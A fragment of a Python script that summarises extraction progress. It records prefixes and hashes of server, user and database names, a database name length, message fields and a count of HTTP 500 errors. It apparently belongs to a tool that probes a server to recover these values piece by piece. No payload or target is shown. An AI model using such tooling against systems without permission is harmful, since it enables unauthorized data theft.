              'prof_name': M.get('prof_name') if M.get('prof_name_verify') == 'T' else None,
              'acc_name_verify': M.get('acc_name_verify'),
              'acc_name': M.get('acc_name') if M.get('acc_name_verify') == 'T' else None,
              'srv_type_pref_len': len(M['srv_type_pref'].get('prefix') or ''),
              'srv_type_pref_sha8': sha8(M['srv_type_pref'].get('prefix') or ''),
              'srv_server_pref_len': len(M['srv_server_pref'].get('prefix') or ''),
              'srv_server_pref_sha8': sha8(M['srv_server_pref'].get('prefix') or ''),
              'srv_user_pref_len': len(M['srv_user_pref'].get('prefix') or ''),
              'srv_user_pref_sha8': sha8(M['srv_user_pref'].get('prefix') or '')}
sm['hist'] = {'hit': H.get('hit'), 'msg_nn': H.get('msg_nn'), 'kw': H.get('kw'),
              'msg_len': H['msg_len'].get('val'),
              'msg_pref_len': len(H['msg_pref'].get('prefix') or ''),
              'msg_pref_sha8': sha8(H['msg_pref'].get('prefix') or '')}
sm['bk'] = {'hit': B.get('hit'), 'pdn_nn': B.get('pdn_nn'), 'bmf_hit': B.get('bmf_hit'),
            'pdn2_nn': B.get('pdn2_nn'), 'pdn_len': B['pdn_len'].get('val'),
            'pdn_pref_len': len(B['pdn_pref'].get('prefix') or ''),
            'pdn_pref_sha8': sha8(B['pdn_pref'].get('prefix') or ''),
            'db_len': B['db_len'].get('val'),
            'db_verify': B.get('db_verify'),
            'db_name': B.get('db_name') if B.get('db_verify') == 'T' else None}
sm['err500_n'] = len(state.get('err500') or [])
print('STATE_JSON ' + json.dumps(sm, ensure_ascii=False))
all_done = done_check()
print('ALL_DONE %s' % all_done)
print('DONE')
